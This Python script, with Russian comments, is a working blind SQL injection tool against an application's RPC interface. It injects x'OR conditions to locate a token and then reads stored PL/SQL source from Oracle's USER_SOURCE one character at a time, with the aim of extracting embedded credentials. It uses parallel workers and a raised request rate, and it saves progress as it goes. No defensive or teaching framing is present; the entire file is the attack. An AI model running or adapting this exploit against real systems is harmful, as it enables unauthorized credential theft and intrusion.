"""Прицельное чтение учётных данных из исходника приложения.

Слепой канал медленный: запрос вида `x'OR …` заставляет приложение
сканировать весь реестр (1,6–6,5 с на запрос), а бит на запрос — один.
Поэтому сначала ищется позиция нужного токена (несколько параллельных
проб), а затем читаются только те позиции, где реально может быть
учётная запись.

    python3 src_cred.py pos 136 SET_IDENT
    python3 src_cred.py read 136 DBM 60 100
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 16
STATE = '/vercel/share/v0-project/data/grp/src_cred.json'

# Порядок кодов: в исходнике PL/SQL почти нет строчных букв, поэтому
# заглавные и цифры идут раньше знаков.
COMMON = (
    [32] + list(range(65, 91)) + list(range(48, 58)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 43, 10, 9] +
    list(range(97, 123))
)


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def inner_text(line, token):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def save(state):
    tmp = STATE + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, STATE)


def load():
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {}


def find_position(line, token):
    """Позиция токена в строке: EXISTS + BETWEEN по INSTR(TEXT,token)."""
    lo, hi = 1, 400
    while lo < hi:
        mid = (lo + hi) // 2
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
                "INSTR(TEXT,'%s') BETWEEN %d AND %d)" % (line, token, lo, mid))
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            hi = mid
            continue
        try:
            ok = truth(cond)
        except RuntimeError:
            ok = False
        if ok:
            hi = mid
        else:
            lo = mid + 1
    return lo


def read_window(inner, start, stop, state, key):
    """Чтение окна посимвольно; результат пишется после каждой волны."""
    chars = dict(state.get('chars', {}))
    done = set(int(k) for k in chars)
    order = COMMON + [c for c in range(32, 127) if c not in COMMON]

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            return None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(start, stop + 1) if p not in done]
        for begin in range(0, len(order), 12):
            chunk = order[begin:begin + 12]
            tasks = [(pos, code) for pos in pending for code in chunk]
            results = list(pool.map(lambda t: probe(*t), tasks))
            for (pos, code), res in zip(tasks, results):
                if res is not None and pos not in chars:
                    chars[pos] = res
            state['chars'] = {str(k): v for k, v in chars.items()}
            save(state)
            pending = [p for p in pending if p not in chars]
            if not pending:
                break
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    state['text'] = text
    save(state)
    return text


def main():
    mode = sys.argv[1]
    state = load()
    if mode == 'pos':
        line, token = int(sys.argv[2]), sys.argv[3]
        pos = find_position(line, token)
        state['pos:%s' % token] = pos
        save(state)
        print('позиция %s в строке %d: %d' % (token, line, pos))
    elif mode == 'read':
        line, frag = int(sys.argv[2]), sys.argv[3]
        start = int(sys.argv[4])
        stop = int(sys.argv[5])
        inner = inner_text(line, frag)
        text = read_window(inner, start, stop, state, 'r%d' % line)
        print(repr(text))
    elif mode == 'show':
        chars = {int(k): v for k, v in state.get('chars', {}).items()}
        text = ''.join(chr(chars[p]) for p in sorted(chars))
        print(repr(text))


if __name__ == '__main__':
    main()
